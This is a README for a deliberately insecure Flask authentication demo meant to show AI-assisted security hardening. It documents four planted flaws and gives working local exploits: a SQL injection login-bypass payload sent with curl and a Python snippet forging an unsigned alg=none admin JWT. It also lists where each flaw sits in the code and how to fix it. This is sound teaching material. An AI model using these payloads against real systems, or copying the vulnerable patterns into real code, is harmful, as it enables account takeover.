# Vulnerable Auth API — Security Loop Demo Repo

A tiny Flask authentication service with **4 deliberate security vulnerabilities**. Perfect for demonstrating how AI Loop Engineering hardens code against real-world attacks.

> ⚠️ **WARNING:** This code is intentionally insecure. Do NOT deploy. Do NOT copy-paste into a real service.

---

## The 4 planted vulnerabilities

Each is drawn from OWASP Top 10 + real-world CVEs.

| # | CWE | Vulnerability | Attack it enables |
|---|---|---|---|
| 1 | CWE-89 | **SQL Injection** in `/login` | Bypass auth: `admin' OR '1'='1' --` logs in without password |
| 2 | CWE-916 | **MD5 password hashing** | Rainbow-table crack in seconds |
| 3 | CWE-798 | **Hardcoded JWT secret** | Source code leak = forge any token |
| 4 | CWE-347 | **JWT `alg=none` accepted** | Forge admin tokens with zero signature |

---

## Setup

```bash
git clone https://github.com/YOUR_USERNAME/vulnerable-auth-demo
cd vulnerable-auth-demo
python -m venv .venv
source .venv/bin/activate
pip install -r requirements.txt
```

Verify the failing baseline:

```bash
pytest -v
# You'll see 4 SECURITY FAILURES + 3 passing baseline tests.
```

Expected initial output:

```
test_can_register_and_login              PASSED
test_wrong_password_rejected              PASSED
test_sql_injection_blocked                FAILED  🚨
test_password_not_stored_as_md5           FAILED  🚨
test_jwt_none_algorithm_rejected          FAILED  🚨
test_jwt_secret_not_hardcoded             FAILED  🚨
test_valid_jwt_still_works_after_fixes    PASSED
```

---

## Prove the attacks work — before running the loop

Show leadership the actual exploit before the fix:

### Attack 1 — SQL Injection

```bash
# Start the app in another terminal: python app.py

# Register a legit admin
curl -X POST http://localhost:5000/register \
  -H "Content-Type: application/json" \
  -d '{"username": "admin", "password": "realpassword", "email": "a@b.c"}'

# 🚨 Log in as admin WITHOUT knowing the password
curl -X POST http://localhost:5000/login \
  -H "Content-Type: application/json" \
  -d '{"username": "admin'\'' OR '\''1'\''=\''1'\'' --", "password": "junk"}'
# → Returns a valid admin token
```

### Attack 2 — JWT alg=none forgery

```python
# forge_token.py
import jwt
forged = jwt.encode({"user_id": 1, "role": "admin"}, "", algorithm="none")
print(forged)
# Use this token as Bearer — endpoint accepts it as admin
```

Leadership sees a REAL exploit succeed. Then you run the loop.

---

## The loop command

See [`LOOP_COMMAND.md`](LOOP_COMMAND.md).

---

## For the presenter — bug locations (hide during demo)

<details>
<summary>Spoilers</summary>

| # | File / Line | Fix |
|---|---|---|
| 1 | `app.py:22` — `JWT_SECRET = "supersecret123"` | Load from `os.environ["JWT_SECRET"]` |
| 2 | `app.py:47` — `hashlib.md5()` | Replace with `bcrypt.hashpw()` |
| 3 | `app.py:91` — f-string SQL query | Use `?` placeholder with tuple |
| 4 | `app.py:127` — `jwt.decode(..., "none", verify_signature=False)` | Restrict to `["HS256"]` and enable signature verification |

</details>
